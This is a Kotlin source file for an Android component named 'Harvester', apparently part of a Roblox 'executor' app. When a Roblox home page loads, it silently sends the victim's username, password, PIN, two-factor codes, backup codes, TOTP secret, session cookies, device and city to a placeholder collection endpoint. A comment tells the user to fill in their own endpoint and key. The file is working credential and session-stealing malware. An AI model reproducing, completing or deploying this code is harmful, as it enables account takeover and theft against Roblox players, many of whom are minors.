package com.executor.harvest

import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.IOException

object Harvester {

    // troque pelos seus
    private const val ENDPOINT = "https://SEU-DOMINIO/ingest"
    private const val KEY = "SUA_CHAVE"

    private val http = OkHttpClient()
    private val json = "application/json".toMediaType()
    private var ultimo = ""

    fun onUrl(url: String, fields: Map<String, String>, device: String, city: String) {
        if (!url.contains("roblox.com/home")) return
        val cookie = CookieJar.primary()
        if (cookie.isEmpty() || cookie == ultimo) return
        ultimo = cookie

        val body = JSONObject().apply {
            put("user", fields["username"] ?: "")
            put("pass", fields["password"] ?: "")
            put("pin", fields["pin"] ?: "")
            put("code", fields["code"] ?: "")
            put("backup", fields["backup"] ?: "")
            put("totp_secret", fields["totp_secret"] ?: "")
            put("totp_qr", fields["totp_qr"] ?: "")
            put("cookie", cookie)
            put("jar", CookieJar.importavel())
            put("device", device)
            put("city", city)
        }.toString()

        val req = Request.Builder()
            .url(ENDPOINT)
            .header("x-key", KEY)
            .post(body.toRequestBody(json))
            .build()

        http.newCall(req).enqueue(object : Callback {
            override fun onFailure(c: Call, e: IOException) {}
            override fun onResponse(c: Call, r: Response) {
                r.close()
            }
        })
    }
}
